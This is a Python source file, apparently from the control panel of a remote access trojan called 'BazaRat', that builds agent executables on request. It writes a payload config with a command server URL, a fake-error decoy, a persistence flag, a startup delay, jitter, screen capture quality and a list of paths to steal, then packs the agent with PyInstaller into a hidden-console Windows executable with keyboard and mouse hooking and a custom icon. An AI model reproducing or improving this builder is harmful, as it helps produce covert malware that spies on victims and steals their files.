from __future__ import annotations

import asyncio
import json
import re
import shutil
import uuid
from datetime import UTC, datetime
from pathlib import Path

from app.config import settings
from app.db.models import BuildJob, BuildStatus
from app.db.session import SessionLocal

PROGRESS_RE = re.compile(r"(\d+)\s*/\s*(\d+)")


class BuildError(Exception):
    pass


async def _set(job_id: uuid.UUID, **fields) -> None:
    async with SessionLocal() as session:
        job = await session.get(BuildJob, job_id)
        if job is None:
            return
        for key, value in fields.items():
            setattr(job, key, value)
        await session.commit()


async def _append_log(job_id: uuid.UUID, line: str) -> None:
    async with SessionLocal() as session:
        job = await session.get(BuildJob, job_id)
        if job is None:
            return
        job.log = (job.log + line)[-65_536:]
        match = PROGRESS_RE.search(line)
        if match:
            done, total = int(match.group(1)), int(match.group(2))
            if total:
                job.progress = min(95, int(done / total * 100))
        await session.commit()


def _prepare_workdir(job_id: uuid.UUID, config: dict) -> Path:
    work = settings.build_dir / str(job_id)
    if work.exists():
        shutil.rmtree(work, ignore_errors=True)
    work.mkdir(parents=True)

    src = settings.agent_source_dir
    if not src.exists():
        raise BuildError(f"agent source not found: {src}")

    shutil.copytree(src, work / "src", ignore=shutil.ignore_patterns("__pycache__", "*.pyc", "build", "dist"))

    payload = {
        "server_url": config["server_url"].rstrip("/"),
        "register_token": config.get("register_token", ""),
        "heartbeat": int(config.get("heartbeat", 30)),
        "fake_error": bool(config.get("fake_error", True)),
        "persistence": bool(config.get("persistence", False)),
        "startup_delay": int(config.get("startup_delay", 0)),
        "mutex": config.get("mutex") or f"BazaRat-{uuid.uuid4().hex[:12]}",
        "jitter": int(config.get("jitter", 20)),
        "screen_quality": int(config.get("screen_quality", 65)),
        "steal_paths": config.get("steal_paths") or [],
    }
    (work / "src" / "build_config.json").write_text(json.dumps(payload, indent=2), encoding="utf-8")
    return work


async def run_build(job_id: uuid.UUID) -> None:
    async with SessionLocal() as session:
        job = await session.get(BuildJob, job_id)
        if job is None:
            return
        config = job.config

    try:
        await _set(job_id, status=BuildStatus.RUNNING, progress=5)
        work = _prepare_workdir(job_id, config)
        name = (config.get("name") or "BazaRat").strip() or "BazaRat"
        icon = Path(config["icon_path"]) if config.get("icon_path") else None

        cmd = [
            "pyinstaller",
            "--noconfirm",
            "--clean",
            "--onefile",
            "--noconsole",
            "--name", name,
            "--distpath", str(work / "dist"),
            "--workpath", str(work / "build"),
            "--specpath", str(work),
            "--add-data", f"{work / 'src' / 'build_config.json'}{';' if __import__('os').name == 'nt' else ':'}.",
            "--hidden-import", "pynput.keyboard._win32",
            "--hidden-import", "pynput.mouse._win32",
            "--hidden-import", "win32timezone",
            "--collect-submodules", "win32com",
            str(work / "src" / "main.py"),
        ]
        if icon and icon.exists():
            cmd[1:1] = ["--icon", str(icon)]

        await _append_log(job_id, f"$ {' '.join(cmd)}\n")
        proc = await asyncio.create_subprocess_exec(
            *cmd,
            cwd=str(work / "src"),
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.STDOUT,
        )
        assert proc.stdout is not None
        async for raw in proc.stdout:
            await _append_log(job_id, raw.decode("utf-8", "replace"))

        code = await proc.wait()
        if code != 0:
            raise BuildError(f"pyinstaller exited with {code}")

        artifacts = list((work / "dist").glob("*.exe")) or list((work / "dist").glob("*"))
        if not artifacts:
            raise BuildError("no artifact produced")

        artifact = artifacts[0]
        final = settings.build_dir / f"{job_id.hex[:12]}_{artifact.name}"
        shutil.move(str(artifact), final)

        await _set(
            job_id,
            status=BuildStatus.SUCCESS,
            progress=100,
            artifact_path=str(final),
            artifact_name=artifact.name,
            size=final.stat().st_size,
            finished_at=datetime.now(UTC),
        )
    except Exception as exc:  # noqa: BLE001
        await _append_log(job_id, f"\n[!] {type(exc).__name__}: {exc}\n")
        await _set(job_id, status=BuildStatus.FAILED, progress=100, finished_at=datetime.now(UTC))


def spawn(job_id: uuid.UUID) -> None:
    asyncio.create_task(run_build(job_id))
